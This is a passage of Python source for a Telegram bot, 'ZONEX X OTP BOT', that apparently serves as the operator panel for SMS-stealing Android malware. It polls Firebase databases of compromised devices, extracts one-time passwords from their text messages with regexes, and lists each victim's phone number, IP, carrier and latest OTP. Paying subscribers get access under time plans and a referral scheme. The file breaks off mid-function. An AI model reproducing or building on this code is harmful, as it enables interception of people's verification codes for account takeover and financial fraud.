
#!/usr/bin/env python3
"""
╔══════════════════════════════════════════╗
║        ZONEX X OTP BOT v4.8              ║
║  Channel Gate · Key Entry · Time Plans   ║
║  Referral · Multi-Firebase · Admin Panel ║
║  + Payment Approval Fix                  ║
║  + Restored Simple Firebase UI           ║
╚══════════════════════════════════════════╝
"""

import os, re, json, logging, string, random, asyncio
from datetime import datetime, timedelta, timezone
from typing import Optional
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ChatMember
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes, MessageHandler, filters, ConversationHandler
)
from telegram.error import TelegramError

# ─── Config ───────────────────────────────────────────────────────────────────
BOT_TOKEN      = os.getenv("BOT_TOKEN", "")
_admin_ids_setting = (
    os.getenv("ADMIN_IDS")
    or os.getenv("ADMIN_ID")
    or os.getenv("ADMIN")
    or "8917259924"
)
ADMIN_IDS      = [int(x.strip()) for x in _admin_ids_setting.split(",") if x.strip()]
ADMIN_USERNAME = "@AG01124"
BOT_DEV        = "@zonexarmy"
DATA_FILE      = "bot/data.json"
AUTO_REFRESH   = 10

# ─── Firebase Configuration ─────────────────────────────────────────────────
FIREBASE_CONFIG = {
    "apiKey": os.getenv("FIREBASE_API_KEY", ""),
    "authDomain": "era-ka-store.firebaseapp.com",
    "projectId": "era-ka-store",
    "storageBucket": "era-ka-store.firebasestorage.app",
    "messagingSenderId": "540743058625",
    "appId": "1:540743058625:web:d0938c9cfa3e4750e48040",
    "measurementId": "G-QZGN0SFYHC",
    "databaseURL": "https://era-ka-store-default-rtdb.firebaseio.com"
}

GAPI_KEY = FIREBASE_CONFIG["apiKey"]
FS_PROJECT = FIREBASE_CONFIG["projectId"]
FS_RTDB_URL = f"https://{FS_PROJECT}-default-rtdb.firebaseio.com/bot_data.json"

DEVICES_PER_PAGE = 6
WELCOME_HOURS  = 1

CHANNELS = ["zonexarmy", "SMARTEARNERS011"]
CH_NAMES = {
    "zonexarmy": "𝐙𝐎𝐍𝐄𝐗 𝐀𝐫𝐞𝐚 💸💸",
    "SMARTEARNERS011": "SMART EARNERS",
}

# ─── Conversation states ──────────────────────────────────────────────────────
WAIT_KEY        = 10
WAIT_FB_URL     = 20
WAIT_FB_LABEL   = 21
WAIT_BROADCAST  = 30
WAIT_PLAN_TIME  = 40
WAIT_PLAN_PRICE = 41
WAIT_ADD_TIME   = 50

logging.basicConfig(format="%(asctime)s | %(levelname)s | %(message)s",
                    level=logging.INFO, datefmt="%Y-%m-%d %H:%M:%S")
logger = logging.getLogger(__name__)

_refresh_lock: asyncio.Lock = None

# ─── Key generator ────────────────────────────────────────────────────────────
def _gen_key_raw(length=10) -> str:
    return "ZONEX-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=length))

# ─── Persistent Storage ───────────────────────────────────────────────────────
def _default_data() -> dict:
    return {
        "users": {},
        "firebase_configs": [
            {"url": "https://paisa-8e4f4-default-rtdb.firebaseio.com",
             "label": "Main DB", "key": ""}
        ],
        "pricing_plans": [
            {"id": "p1", "hours": 24,  "price": 30,  "label": "1 Din (24h)"},
            {"id": "p2", "hours": 168, "price": 100, "label": "7 Din (168h)"},
            {"id": "p3", "hours": 720, "price": 500, "label": "30 Din (720h)"},
        ],
        "referral_hours": 1,
        "upi_id": "",
        "qr_file_id": "",
        "pending_payments": {},
        "maintenance": False,
    }

def load_data() -> dict:
    try:
        if os.path.exists(DATA_FILE):
            with open(DATA_FILE) as f:
                d = json.load(f)
            d.pop("activation_codes", None)
            for uid, u in d.get("users", {}).items():
                u.setdefault("key",            _gen_key_raw())
                u.setdefault("expires_at",     None)
                u.setdefault("referred_by",    None)
                u.setdefault("referral_count", 0)
                u.setdefault("channels_done",  False)
                u.setdefault("key_verified",   False)
                u.setdefault("banned",         False)
            d.setdefault("pricing_plans", _default_data()["pricing_plans"])
            d.setdefault("referral_hours", 1)
            d.setdefault("upi_id", "")
            d.setdefault("qr_file_id", "")
            d.setdefault("pending_payments", {})
            d.setdefault("maintenance", False)
            return d
    except Exception as e:
        logger.error(f"load_data: {e}")
    return _default_data()

def save_data(d: dict):
    os.makedirs(os.path.dirname(DATA_FILE), exist_ok=True)
    try:
        with open(DATA_FILE, "w") as f:
            json.dump(d, f, indent=2)
    except Exception as e:
        logger.error(f"save_data local write failed: {e}")
    try:
        loop = asyncio.get_running_loop()
        loop.create_task(_push_firestore(d))
    except RuntimeError:
        pass

async def _push_firestore(d: dict):
    if not GAPI_KEY:
        return
    try:
        payload = json.dumps(d, separators=(",", ":"))
        url = f"{FS_RTDB_URL}?auth={GAPI_KEY}"
        async with _get_session().put(url, data=payload,
                         headers={"Content-Type": "application/json"}) as r:
            if r.status in (200, 201):
                logger.info("✅ Firebase RTDB save successful")
            else:
                body = await r.text()
                logger.warning(f"❌ Firebase RTDB save failed: {r.status}")
    except Exception as e:
        logger.warning(f"❌ Firebase RTDB push error: {e}")

async def _load_firestore() -> bool:
    if not GAPI_KEY:
        return False
    try:
        url = f"{FS_RTDB_URL}?auth={GAPI_KEY}"
        async with _get_session().get(url) as r:
            if r.status == 200:
                d = await r.json()
                if not isinstance(d, dict):
                    return False
                d.pop("activation_codes", None)
                for uid, u in d.get("users", {}).items():
                    u.setdefault("key",            _gen_key_raw())
                    u.setdefault("expires_at",     None)
                    u.setdefault("referred_by",    None)
                    u.setdefault("referral_count", 0)
                    u.setdefault("channels_done",  False)
                    u.setdefault("key_verified",   False)
                    u.setdefault("banned",         False)
                d.setdefault("pricing_plans",    _default_data()["pricing_plans"])
                d.setdefault("referral_hours",   1)
                d.setdefault("upi_id",           "")
                d.setdefault("qr_file_id",       "")
                d.setdefault("pending_payments", {})
                d.setdefault("maintenance",      False)

                global data
                data = d
                os.makedirs(os.path.dirname(DATA_FILE), exist_ok=True)
                with open(DATA_FILE, "w") as f:
                    json.dump(d, f, indent=2)
                logger.info(f"✅ Firebase RTDB load OK — {len(d.get('users',{}))} users")
                return True
    except Exception as e:
        logger.warning(f"Firebase load error: {e}")
    return False

data = load_data()

async def _sync_from_firebase_on_startup():
    await _load_firestore()

def get_referral_hours() -> float:
    return float(data.get("referral_hours", 1))

# ─── Cache ────────────────────────────────────────────────────────────────────
device_cache: dict   = {}
otp_cache:    dict   = {}
last_refresh         = "Never"
fb_last_sync: dict   = {}
fb_conn_status: dict = {}

_http_session: Optional[aiohttp.ClientSession] = None

def _get_session() -> aiohttp.ClientSession:
    global _http_session
    if _http_session is None or _http_session.closed:
        connector = aiohttp.TCPConnector(limit=30, ttl_dns_cache=300, enable_cleanup_closed=True)
        _http_session = aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=6))
    return _http_session

# ─── Time helpers ─────────────────────────────────────────────────────────────
IST = timezone(timedelta(hours=5, minutes=30))

def now_dt() -> datetime:
    return datetime.now(IST).replace(tzinfo=None)

def now_str() -> str:
    return now_dt().strftime("%Y-%m-%d %H:%M:%S")

def expires_dt(uid: int) -> Optional[datetime]:
    s = data["users"].get(str(uid), {}).get("expires_at")
    if not s: return None
    try: return datetime.strptime(s, "%Y-%m-%d %H:%M:%S")
    except: return None

def time_left_str(uid: int) -> str:
    if is_admin(uid): return "∞ Unlimited"
    exp = expires_dt(uid)
    if not exp: return "❌ No Access"
    diff = exp - now_dt()
    if diff.total_seconds() <= 0: return "⏰ Expired"
    h = int(diff.total_seconds() // 3600)
    m = int((diff.total_seconds() % 3600) // 60)
    if h >= 24: return f"✅ {h//24}d {h%24}h {m}m"
    return f"✅ {h}h {m}m"

def time_left_detailed(uid: int) -> str:
    if is_admin(uid): return "∞ Unlimited"
    exp = expires_dt(uid)
    if not exp: return "❌ No Access"
    diff = exp - now_dt()
    if diff.total_seconds() <= 0: return f"⏰ Expired ({exp.strftime('%d/%m %H:%M')})"
    h = int(diff.total_seconds() // 3600)
    m = int((diff.total_seconds() % 3600) // 60)
    exp_str = exp.strftime('%d/%m/%Y %H:%M')
    if h >= 24: return f"✅ {h//24}d {h%24}h {m}m left\n   📅 Expires: {exp_str}"
    return f"✅ {h}h {m}m left\n   📅 Expires: {exp_str}"

def add_hours(uid: int, hours: float):
    """FIXED: Auto-creates user if missing, prevents KeyError."""
    try:
        hours = float(hours)
    except (TypeError, ValueError):
        logger.error(f"add_hours: invalid hours value {hours!r} for uid {uid}")
        raise ValueError(f"Invalid hours: {hours}")

    uid_s = str(uid)
    if uid_s not in data["users"]:
        logger.warning(f"add_hours: user {uid} not found, creating record")
        data["users"][uid_s] = {
            "username": "manual", "name": "manual", "joined": now_str(),
            "key": _gen_key_raw(), "expires_at": None, "referred_by": None,
            "referral_count": 0, "channels_done": True, "key_verified": True,
            "banned": False,
        }

    exp = expires_dt(uid)
    base = now_dt() if (not exp or exp < now_dt()) else exp
    new_exp = base + timedelta(hours=hours)
    if new_exp < now_dt() and hours < 0:
        new_exp = now_dt() - timedelta(seconds=1)
    data["users"][uid_s]["expires_at"] = new_exp.strftime("%Y-%m-%d %H:%M:%S")
    save_data(data)
    logger.info(f"add_hours: uid={uid} +{hours}h → new expiry {data['users'][uid_s]['expires_at']}")

def set_expiry(uid: int, dt: datetime):
    data["users"][str(uid)]["expires_at"] = dt.strftime("%Y-%m-%d %H:%M:%S")
    save_data(data)

# ─── User helpers ─────────────────────────────────────────────────────────────
def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def is_banned(uid: int) -> bool:
    return bool(data["users"].get(str(uid), {}).get("banned", False))

def has_access(uid: int) -> bool:
    if is_admin(uid): return True
    if is_banned(uid): return False
    exp = expires_dt(uid)
    return bool(exp and exp > now_dt())

def ensure_user(uid: int, username: str, name: str, referred_by: Optional[int] = None) -> dict:
    uid_s = str(uid)
    if uid_s not in data["users"]:
        key = _gen_key_raw()
        while any(u.get("key") == key for u in data["users"].values()):
            key = _gen_key_raw()
        data["users"][uid_s] = {
            "username": username or "", "name": name or "",
            "joined": now_str(), "key": key,
            "expires_at": None, "referred_by": referred_by,
            "referral_count": 0, "channels_done": False,
            "key_verified": False, "banned": False,
        }
        save_data(data)
    return data["users"][uid_s]

def get_key(uid: int) -> str:
    return data["users"].get(str(uid), {}).get("key", "—")

async def check_channels(bot, uid: int) -> tuple[bool, list[str]]:
    missing = []
    for ch in CHANNELS:
        try:
            m = await bot.get_chat_member(f"@{ch}", uid)
            if m.status in (ChatMember.LEFT, ChatMember.BANNED):
                missing.append(ch)
        except TelegramError:
            pass
    return len(missing) == 0, missing

def kb_channels(missing: list[str]) -> InlineKeyboardMarkup:
    rows = []
    for ch in missing:
        rows.append([InlineKeyboardButton(CH_NAMES.get(ch, f"@{ch}"), url=f"https://t.me/{ch}")])
    rows.append([InlineKeyboardButton("✅ Continue Verify", callback_data="check_join")])
    return InlineKeyboardMarkup(rows)

# ─── OTP & Device Number Helpers ─────────────────────────────────────────────
def extract_otp(text: str) -> Optional[str]:
    pats = [
        r'(?:OTP|One[\s\-]?Time[\s\-]?Password)\s*(?:is|:|\s)\s*(\d{4,8})',
        r'(\d{4,8})\s+(?:is\s+)?(?:your|the)\s+(?:OTP|One[\s\-]?Time)',
        r'(?:verification\s+code|verify\s+code|auth\s+code|login\s+code)\s*[:\-]?\s*(\d{4,8})',
        r'(?:code|passcode|security\s+code|access\s+code)\s*[:\-]\s*(\d{4,8})',
        r'(?:your|the)\s+(?:OTP|code|PIN|passcode)\s+(?:is\s+)?(\d{4,8})',
        r'(?:PIN|pin)\s*[:\-]\s*(\d{4,8})',
        r'\b(\d{6})\s+(?:is\s+)?(?:your|the|this)\b',
        r'(?:is|:)\s+(\d{6})\b',
        r'(?:is|:)\s+(\d{4})\b',
        r'(?:is|:)\s+(\d{8})\b',
        r'(?:is|:)\s+(\d{5})\b',
        r'(?:use|enter|share)\s+(?:this\s+)?(?:OTP|code)\s*[:\-]?\s*(\d{4,8})',
        r'\b(\d{6})\b',
        r'\b(\d{8})\b',
        r'\b(\d{5})\b',
        r'\b(\d{4})\b',
    ]
    skip = {
        '2023','2024','2025','2026','2027','2028','2029','2030',
        '1234','0000','1111','2222','3333','4444','5555','6666','7777','8888','9999',
        '12345','123456','000000','111111',
    }
    for p in pats:
        m = re.search(p, text, re.IGNORECASE)
        if m and m.group(1) not in skip:
            return m.group(1)
    return None

def _parse_ts_dt(ts) -> Optional[datetime]:
    try:
        if isinstance(ts, (int, float)):
            t = int(ts)
            if t < 1e12: t *= 1000
            return datetime.utcfromtimestamp(t / 1000) + timedelta(hours=5, minutes=30)
        if isinstance(ts, str) and ts.strip():
            clean = ts.replace(" | ", " ").replace("|", " ").strip()
            for fmt in ("%Y-%m-%dT%H:%M:%S", "%d/%m/%Y %H:%M:%S", "%d-%m-%Y %H:%M:%S", "%d/%m/%Y, %H:%M:%S", "%d-%m-%Y %H:%M", "%d/%m/%Y %H:%M", "%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M"):
                try: return datetime.strptime(clean[:19], fmt)
                except: pass
    except: pass
    return None

def fmt_ts(ts) -> str:
    try:
        if isinstance(ts, (int, float)):
            t = int(ts)
            if t < 1e12: t *= 1000
            return (datetime.utcfromtimestamp(t/1000) + timedelta(hours=5, minutes=30)).strftime("%d/%m/%Y %H:%M")
        if isinstance(ts, str) and ts.strip():
            clean = ts.replace(" | ", " ").replace("|", " ").strip()
            for fmt in ("%Y-%m-%dT%H:%M:%S", "%d/%m/%Y %H:%M:%S", "%d-%m-%Y %H:%M:%S", "%d/%m/%Y, %H:%M:%S", "%d-%m-%Y %H:%M", "%d/%m/%Y %H:%M", "%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M"):
                try: return datetime.strptime(clean[:19], fmt).strftime("%d/%m/%Y %H:%M")
                except: pass
            return clean[:16]
    except: pass
    return "—"

async def fb_get(url: str, path: str, key: str = "") -> Optional[dict]:
    base = url.rstrip("/")
    ep   = f"{base}/{path}.json" + (f"?auth={key}" if key else "")
    try:
        async with _get_session().get(ep) as r:
            return await r.json() if r.status == 200 else None
    except Exception as e:
        logger.warning(f"fb_get [{path}]: {e}")
    return None

async def fetch_otps(url: str, key: str, dev_id: str):
    raw = await fb_get(url, f"messages/{dev_id}", key)
    if raw is None:
        raw = await fb_get(url, f"clients/{dev_id}/messages", key)
    if not isinstance(raw, dict): return [], None

    otps: list  = []
    last_any_dt = None

    for msg in reversed(list(raw.values())[-50:]):
        if not isinstance(msg, dict): continue
        body   = str(msg.get("message") or msg.get("body") or msg.get("text") or "")
        sender = str(msg.get("sender") or msg.get("from") or msg.get("address") or "Unknown")
        ts     = msg.get("dateTime") or msg.get("date") or msg.get("timestamp") or ""
        msg_dt = _parse_ts_dt(ts)

        if msg_dt and (last_any_dt is None or msg_dt > last_any_dt):
            last_any_dt = msg_dt

        otp = extract_otp(body)
        if otp:
            otps.append({"otp": otp, "sender": sender, "time": fmt_ts(ts), "msg": body[:300], "_dt": msg_dt})
    return otps, last_any_dt

# ─── Device Number Extract & Parse Helper (FIXED) ────────────────────────────
def _extract_device_phone(info: dict) -> str:
    """Handles flat fields, SIM arrays, SIM dicts, nested JSON perfectly."""
    if not isinstance(info, dict):
        return "—"

    # 1. Try flat fields first
    for field in ("mobNo", "phoneNumber", "phone", "mobile", "Mobile", "phone_number", "PhoneNumber", "msisdn", "sim_number"):
        v = info.get(field)
        if v and str(v).strip() not in ("", "None", "null", "—", "-", "Unknown", "unknown"):
            return str(v).strip()

    # 2. Try SIM data (List or Dict)
    sims = info.get("sims") or info.get("sim") or info.get("simInfo") or {}
    sim_list = list(sims.values()) if isinstance(sims, dict) else (sims if isinstance(sims, list) else [])

    for sim in sim_list:
        if not isinstance(sim, dict): continue
        for field in ("phoneNumber", "phone", "number", "mobNo", "msisdn"):
            v = sim.get(field)
            if v and str(v).strip() not in ("", "None", "null", "—", "-", "Unknown", "unknown"):
                return str(v).strip()
    return "—"

def _normalize_phone(ph: str) -> str:
    ph = str(ph).strip()
    digits = re.sub(r"[\s\-\.\(\)]", "", ph)
    pure = digits.lstrip("+")
    if not pure.isdigit(): return ph
    if len(pure) == 10 and pure[0] in "6789": return f"+91{pure}"
    if len(pure) == 12 and pure.startswith("91"): return f"+{pure}"
    if digits.startswith("+"): return digits
    return f"+{pure}"

def _has_valid_phone(info: dict) -> bool:
    ph = str(info.get("phone", "")).strip()
    if not ph: return False
    low = ph.lower()
    bad_words = {"unknown", "none", "null", "n/a", "na", "no number", "not available", "unavailable", "undefined", "invalid"}
    if low in bad_words or low in ("—", "-", "–"): return False
    if low.endswith("new") or " " in ph: return False
    stripped = ph.lstrip("+")
    if not stripped.isdigit() or len(stripped) < 6: return False
    return True

async def refresh_firebase(cfg: dict):
    url, key, label = cfg["url"], cfg.get("key",""), cfg["label"]
    clients = await fb_get(url, "clients", key)
    if not isinstance(clients, dict):
        fb_conn_status[label] = "error"
        return

    valid = []
    for dev_id, info in clients.items():
        if not isinstance(info, dict): continue
        phone = _extract_device_phone(info)
        valid.append((dev_id, info, phone))

    async def _fetch_one(dev_id):
        try: return await fetch_otps(url, key, dev_id)
        except Exception: return [], None

    results = await asyncio.gather(*[_fetch_one(dev_id) for dev_id, _, _ in valid])

    devs, otps_map = {}, {}
    for (dev_id, info, phone), (raw_otps, _last_msg_dt) in zip(valid, results):
        phone_ok = _has_valid_phone({"phone": phone})
        fb_status = bool(info.get("status") or info.get("isOnline") or info.get("is_online") or info.get("online"))
        is_online  = fb_status and phone_ok

        ts_raw = (info.get("lastSeen") or info.get("last_seen") or info.get("lastOnline") or "")
        devs[dev_id] = {
            "online": is_online, "phone": phone,
            "name": str(info.get("modelName") or info.get("model") or dev_id),
            "battery": str(info.get("battery","—")),
            "android": str(info.get("androidV") or info.get("androidVersion","—")),
            "network": str(info.get("service_provider") or info.get("provider","—")),
            "ip": str(info.get("ip_address","—")), "last_seen": fmt_ts(ts_raw),
        }
        otps_map[dev_id] = raw_otps[:10]

    device_cache[label]    = devs
    otp_cache[label]       = otps_map
    fb_last_sync[label]    = now_dt().strftime("%H:%M:%S")
    fb_conn_status[label]  = "ok"

async def refresh_clients_only(cfg: dict):
    url, key, label = cfg["url"], cfg.get("key", ""), cfg["label"]
    clients = await fb_get(url, "clients", key)
    if not isinstance(clients, dict):
        fb_conn_status[label] = "error"
        return
        
    devs = {}
    for dev_id, info in clients.items():
        if not isinstance(info, dict): continue
        phone = _extract_device_phone(info) # Uses fixed extractor
        phone_ok  = _has_valid_phone({"phone": phone})
        fb_status = bool(info.get("status") or info.get("isOnline") or info.get("is_online") or info.get("online"))
        is_online = fb_status and phone_ok
        ts_raw    = (info.get("lastSeen") or info.get("last_seen") or info.get("lastOnline") or "")
        devs[dev_id] = {
            "online": is_online, "phone": phone,
            "name": str(info.get("modelName") or info.get("model") or dev_id),
            "battery": str(info.get("battery", "—")),
            "android": str(info.get("androidV") or info.get("androidVersion", "—")),
            "network": str(info.get("service_provider") or info.get("provider", "—")),
            "ip": str(info.get("ip_address", "—")), "last_seen": fmt_ts(ts_raw),
        }
    device_cache[label]   = devs
    fb_last_sync[label]   = now_dt().strftime("%H:%M:%S")
    fb_conn_status[label] = "ok"

async def refresh_all():
    global last_refresh, _refresh_lock
    if _refresh_lock is None: _refresh_lock = asyncio.Lock()
    if _refresh_lock.locked():
        async with _refresh_lock: return
    async with _refresh_lock:
        async def _safe(cfg):
            try: await refresh_firebase(cfg)
            except Exception as e:
                logger.error(f"Refresh [{cfg['label']}]: {e}")
                fb_conn_status[cfg["label"]] = "error"
        await asyncio.gather(*[_safe(cfg) for cfg in data["firebase_configs"]])
        last_refresh = now_dt().strftime("%H:%M:%S")

def count_online() -> int:
    return sum(1 for dm in device_cache.values() for d in dm.values() if d.get("online") and _has_valid_phone(d))

def count_total() -> int:
    return sum(len(dm) for dm in device_cache.values())

def count_otps() -> int:
    return sum(len(ol) for om in otp_cache.values() for ol in om.values())

def all_online() -> list:
    return [(lb, did, info) for lb, dm in device_cache.items() for did, info in dm.items() if info.get("online") and _has_valid_phone(info)]

def resolve_label(esc: str) -> str:
    for cfg in data["firebase_configs"]:
        if cfg["label"].replace(":","_") == esc or cfg["label"] == esc: return cfg["label"]
    return esc

# ─── Text builders ────────────────────────────────────────────────────────────
def txt_welcome_panel(name: str, uid: int) -> str:
    tl  = time_left_str(uid)
    on  = count_online()
    otp = count_otps()
    dbs = len(data['firebase_configs'])
    return (
        f"🤖 <b>ZONEX X OTP Bot</b>\n{'━'*28}\n\n"
        f"👋 Hey, <b>{name}!</b>\n⏱ Access  ›  <b>{tl}</b>\n\n"
        f"<b>📡 Live Status</b>\n"
        f"  ├ 🟢 Online   <code>{on}</code> device{'s' if on!=1 else ''}\n"
        f"  ├ 🔑 OTPs     <code>{otp}</code>\n  └ 🔥 Firebase  <code>{dbs}</code> DB\n\n"
        f"<i>🕐 Last sync: {last_refresh}  ·  auto {AUTO_REFRESH}s</i>"
    )

def txt_device_card(label: str, dev_id: str) -> str:
    info  = device_cache.get(label, {}).get(dev_id, {})
    otps  = otp_cache.get(label, {}).get(dev_id, [])
    phone = _normalize_phone(info.get('phone','—'))
    battery, android = str(info.get('battery','—')), str(info.get('android','—'))
    network, ip = str(info.get('network','—')), str(info.get('ip','—'))
    last_seen = str(info.get('last_seen','—'))

    header = (
        f"📱 <b><code>{phone}</code></b>  <i>(tap to copy)</i>\n{'━'*28}\n"
        f"🔋 Battery  ›  <code>{battery}</code>\n🤖 Android  ›  <code>{android}</code>\n"
        f"📡 Network  ›  <code>{network}</code>\n🌐 IP       ›  <code>{ip}</code>\n"
        f"🕐 Last Seen›  <code>{last_seen}</code>\n🔥 DB       ›  <code>{label}</code>\n\n"
        f"<b>🔑 Latest OTP</b>\n{'─'*28}"
    )
    lines = [header]
    if otps:
        e = otps[0]
        lines.append(f"\n  ⚡ <b><code>{e['otp']}</code></b>\n  📤 <i>{e['sender']}</i>\n  🕐 {e['time']}")
    else:
        lines.append("\n  ❌ <i>Koi recent OTP nahi mila</i>")
    return "".join(lines)

def txt_otp_alert(label: str, dev_id: str, e: dict, info: dict) -> str:
    return (
        f"⚡ <b>OTP ALERT</b> ⚡\n{'━'*30}\n\n"
        f"🔢  <b><code>{e['otp']}</code></b>\n\n{'━'*30}\n"
        f"📞 <code>{_normalize_phone(info.get('phone','—'))}</code>\n"
        f"📤 {e['sender']}\n🕐 {e['time']}\n{'─'*30}\n"
        f"💬 <i>{e['msg'][:200]}{'…' if len(e['msg'])>200 else ''}</i>\n{'━'*30}\n"
        f"🤖 <b>ZONEX X OTP Bot</b>  ·  {BOT_DEV}"
    )

def txt_user_panel(uid: int) -> str:
    u, key = data["users"].get(str(uid), {}), get_key(uid)
    refs, rh = u.get("referral_count", 0), get_referral_hours()
    tl = time_left_detailed(uid)
    return (
        f"🔑 <b>KEY SYSTEM</b>\n{'━'*28}\n\n"
        f"🆔 User ID\n   <code>{uid}</code>\n\n"
        f"⏱ Access Status\n   <b>{tl}</b>\n\n"
        f"🗝 Permanent Key\n   <code>{key}</code>\n\n"
        f"👥 Referrals  ›  <b>{refs}</b>  <i>(+{int(refs*rh)}h earned)</i>\n{'─'*28}\n"
        f"<i>Key kabhi nahi badlegi — sirf tumhari hai 🔒</i>"
    )

def txt_stats() -> str:
    active = sum(1 for s, u in data["users"].items() if has_access(int(s)))
    return (
        f"📊 <b>System Stats</b>\n{'━'*28}\n\n"
        f"<b>Devices</b>\n  ├ 🟢 Online    <code>{count_online()}</code>\n  └ 📱 Total     <code>{count_total()}</code>\n\n"
        f"<b>Data</b>\n  ├ 🔑 OTPs      <code>{count_otps()}</code>\n  └ 🔥 Firebase  <code>{len(data['firebase_configs'])}</code> DB\n\n"
        f"<b>Users</b>\n  ├ 👥 Total     <code>{len(data['users'])}</code>\n  └ ✅ Active    <code>{active}</code>\n\n"
        f"<i>🕐 Last sync: {last_refresh}</i>"
    )

def txt_expired(name: str) -> str:
    rh = get_referral_hours()
    return (
        f"⏰ <b>Access Khatam!</b>\n{'━'*28}\n\n"
        f"Arre <b>{name}</b>, tumhara time khatam ho gaya! 😔\n\n"
        f"<b>Wapas aane ke 2 tarike:</b>\n\n"
        f"💰 <b>Buy Key</b>\n   Plan kharido, turant access milega\n\n"
        f"👥 <b>Refer & Earn</b>\n   Ek dost = FREE <b>+{rh:.0f}h</b> access! Bilkul free!\n{'─'*28}\n"
        f"<i>Refer link ke liye 👇 button dabao</i>"
    )

# ─── Keyboards ────────────────────────────────────────────────────────────────
def kb_main(uid: int) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton("📱 Online Devices", callback_data="online:0"), InlineKeyboardButton("📊 Statistics", callback_data="stats")],
        [InlineKeyboardButton("🔑 KEY SYSTEM", callback_data="user_panel"), InlineKeyboardButton("🔄 Refresh", callback_data="refresh")],
    ]
    if is_admin(uid): rows.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    return InlineKeyboardMarkup(rows)

def kb_back(page: str = "main_menu") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🏠 Menu", callback_data=page), InlineKeyboardButton("🔄 Refresh", callback_data="refresh")]])

def kb_online(devices: list, page: int) -> InlineKeyboardMarkup:
    start, chunk = page * DEVICES_PER_PAGE, devices[page * DEVICES_PER_PAGE : page * DEVICES_PER_PAGE + DEVICES_PER_PAGE]
    rows = []
    for i in range(0, len(chunk), 2):
        row = []
        for lb, did, info in chunk[i:i+2]:
            cnt = len(otp_cache.get(lb,{}).get(did,[]))
            ph_short = _normalize_phone(info.get("phone","—"))[-10:]
            esc = lb.replace(":","_")
            row.append(InlineKeyboardButton(f"🟢 {ph_short} [{cnt}🔑]", callback_data=f"dev:{esc}:{did}:{page}"))
        rows.append(row)
    nav, total = [], max(1,(len(devices)+DEVICES_PER_PAGE-1)//DEVICES_PER_PAGE)
    if page > 0: nav.append(InlineKeyboardButton("◀️", callback_data=f"online:{page-1}"))
    nav.append(InlineKeyboardButton(f"📄 {page+1}/{total}", callback_data=f"pgsel:{page}:{total}"))
    if start+DEVICES_PER_PAGE < len(devices): nav.append(InlineKeyboardButton("▶️", callback_data=f"online:{page+1}"))
    if nav: rows.append(nav)
    rows.append([InlineKeyboardButton("🏠 Menu", callback_data="main_menu"), InlineKeyboardButton("🔄 Refresh", callback_data="refresh")])
    return InlineKeyboardMarkup(rows)

def kb_device(label: str, dev_id: str, page: int = 0) -> InlineKeyboardMarkup:
    esc = label.replace(":","_")
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("✅ Check OTP", callback_data=f"rfr:{esc}:{dev_id}:{page}"), InlineKeyboardButton("📩 All OTPs", callback_data=f"allotp:{esc}:{dev_id}:{page}")],
        [InlineKeyboardButton("◀️ Back", callback_data=f"online:{page}"), InlineKeyboardButton("🏠 Menu", callback_data="main_menu")],
    ])

def kb_user_panel() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔑 My Key", callback_data="my_key"), InlineKeyboardButton("💰 Buy Key", callback_data="buy")],
        [InlineKeyboardButton("👥 Refer & Earn", callback_data="refer"), InlineKeyboardButton("🏠 Menu", callback_data="main_menu")],
    ])

def kb_expired() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("💰 Buy Key", callback_data="buy"), InlineKeyboardButton("👥 Refer & Earn", callback_data="refer")]])

def kb_plans_user() -> InlineKeyboardMarkup:
    plans = data.get("pricing_plans", [])
    rows = []
    for p in plans:
        h = p['hours']
        dur = f"{int(h//720)} Month" if h >= 720 else (f"{int(h//168)} Week" if h >= 168 else (f"{int(h//24)} Din" if h >= 24 else f"{h}h"))
        rows.append([InlineKeyboardButton(f"📦 {dur} · {int(h)}h · ₹{p['price']}", callback_data=f"buy_plan:{p['id']}")])
    rows.append([InlineKeyboardButton("◀️ KEY SYSTEM", callback_data="user_panel")])
    return InlineKeyboardMarkup(rows)

def kb_admin() -> InlineKeyboardMarkup:
    pending_count = sum(1 for p in data.get("pending_payments", {}).values() if p.get("status") == "pending")
    pend_label = f"📋 Payments ({pending_count})" if pending_count else "📋 Payments"
    maint = data.get("maintenance", False)
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔥 Firebase DBs", callback_data="adm_firebase"), InlineKeyboardButton("👥 Users", callback_data="adm_users")],
        [InlineKeyboardButton("💰 Pricing Plans", callback_data="adm_plans"), InlineKeyboardButton("📢 Broadcast", callback_data="adm_broadcast")],
        [InlineKeyboardButton("⏱ Time (Add/Ghata)", callback_data="adm_add_time"), InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("🎁 Refer Reward", callback_data="adm_refer_hours"), InlineKeyboardButton("💳 Set UPI", callback_data="adm_set_upi")],
        [InlineKeyboardButton("📸 Set QR Code", callback_data="adm_set_qr"), InlineKeyboardButton(pend_label, callback_data="adm_pending")],
        [InlineKeyboardButton("🚫 Ban / Unban", callback_data="adm_ban_list"), InlineKeyboardButton("🟢 Maintenance: OFF" if not maint else "🔴 Maintenance: ON", callback_data="adm_maintenance")],
        [InlineKeyboardButton("🏠 Menu", callback_data="main_menu")],
    ])

def _fb_online_count(label: str) -> int:
    return sum(1 for d in device_cache.get(label, {}).values() if d.get("online") and _has_valid_phone(d))

def _fb_total_count(label: str) -> int:
    return len(device_cache.get(label, {}))

# ─── RESTORED ORIGINAL FIREBASE PANEL ────────────────────────────────────────
def txt_firebase_panel() -> str:
    total_on, total_dev, total_dbs = count_online(), count_total(), len(data["firebase_configs"])
    lines = [
        "🔥 <b>Firebase Management</b>", f"{'━'*28}",
        f"📊 DBs: <b>{total_dbs}</b>  ·  🟢 Online: <b>{total_on}</b>  ·  📱 Total: <b>{total_dev}</b>",
        f"🕐 Last Global Sync: <code>{last_refresh}</code>", f"{'─'*28}",
    ]
